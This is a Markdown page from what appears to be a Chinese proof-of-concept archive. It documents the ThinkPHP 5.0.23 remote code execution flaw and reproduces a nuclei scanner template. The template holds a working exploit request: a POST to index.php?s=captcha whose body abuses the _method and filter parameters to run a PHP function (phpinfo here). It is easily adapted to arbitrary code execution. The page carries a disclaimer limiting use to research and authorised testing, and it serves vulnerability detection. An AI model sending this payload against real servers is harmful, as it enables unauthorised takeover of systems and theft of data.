---
title: 'thinkphp-5023-rce: ThinkPHP 5.0.23 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ThinkPHP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/thinkphp/thinkphp-5023-rce.yaml
biupoc_url: https://poc.biu.life/ti/mf0RdlzpeWsapvU8fFpbUXeM7IqvJtc4G_QCbud-Tq4W-EXxnQ-uki3XolHYxMLdWQCjHFcCvvI7TmT_leIkHSqYCH23LYQ1JuZaPlIMrfg
references:
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5.0.23-rce/README.md
- https://www.exploit-db.com/exploits/45978
- https://nsfocusglobal.com/thinkphp-5-0-5-0-23-5-1-0-5-1-31-and-5-2-remote-code-execution-vulnerability-handling-guide/
- https://pentest-tools.com/vulnerabilities-exploits/thinkphp-5023-remote-code-execution_27114
- https://www.exploit-db.com/exploits/46150
- https://nvd.nist.gov/vuln/detail/CVE-2018-20062
- https://blog.nsfocus.net/thinkphp-full-version-rce-vulnerability-analysis/
- https://www.vulncheck.com/advisories/thinkphp-remote-code-execution-via-invokefunction
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5.0.23-rce/README.zh-cn.md
---

# thinkphp-5023-rce: ThinkPHP 5.0.23 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mf0RdlzpeWsapvU8fFpbUXeM7IqvJtc4G_QCbud-Tq4W-EXxnQ-uki3XolHYxMLdWQCjHFcCvvI7TmT_leIkHSqYCH23LYQ1JuZaPlIMrfg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ThinkPHP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ThinkPHP 5.0.23 is susceptible to remote code execution. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.

## PoC

```yaml
id: thinkphp-5023-rce

info:
  name: ThinkPHP 5.0.23 - Remote Code Execution
  author: dr_set
  severity: critical
  description: ThinkPHP 5.0.23 is susceptible to remote code execution. An attacker can execute malware, obtain sensitive information, modify data, and/or gain full control over a compromised system without entering necessary credentials.
  reference:
    - https://github.com/vulhub/vulhub/tree/0a0bc719f9a9ad5b27854e92bc4dfa17deea25b4/thinkphp/5.0.23-rce
  classification:
    cwe-id: CWE-95,CWE-470
  metadata:
    max-request: 1
  tags: thinkphp,rce,vuln

http:
  - method: POST
    path:
      - "{{BaseURL}}/index.php?s=captcha"

    headers:
      Content-Type: application/x-www-form-urlencoded

    body: "_method=__construct&filter[]=phpinfo&method=get&server[REQUEST_METHOD]=1"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "PHP Extension"
          - "PHP Version"
          - "ThinkPHP"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100e8f739a7a86484f7fc20f94f6279a931ab839542655ac0ba99b4dc74eb0fc361022100c1b7eada165de76aa1af250fb9d12d0239aeeb0db7910a255eeb087326bceb06:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_thinkphp-5023-rce-thinkphp-5-0-23-remote-code-execution.yaml`](../../pocs/2025/2025_thinkphp-5023-rce-thinkphp-5-0-23-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/thinkphp/thinkphp-5023-rce.yaml
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5.0.23-rce/README.md
- https://www.exploit-db.com/exploits/45978
- https://nsfocusglobal.com/thinkphp-5-0-5-0-23-5-1-0-5-1-31-and-5-2-remote-code-execution-vulnerability-handling-guide/
- https://pentest-tools.com/vulnerabilities-exploits/thinkphp-5023-remote-code-execution_27114
- https://www.exploit-db.com/exploits/46150
- https://nvd.nist.gov/vuln/detail/CVE-2018-20062
- https://blog.nsfocus.net/thinkphp-full-version-rce-vulnerability-analysis/
- https://www.vulncheck.com/advisories/thinkphp-remote-code-execution-via-invokefunction
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5.0.23-rce/README.zh-cn.md
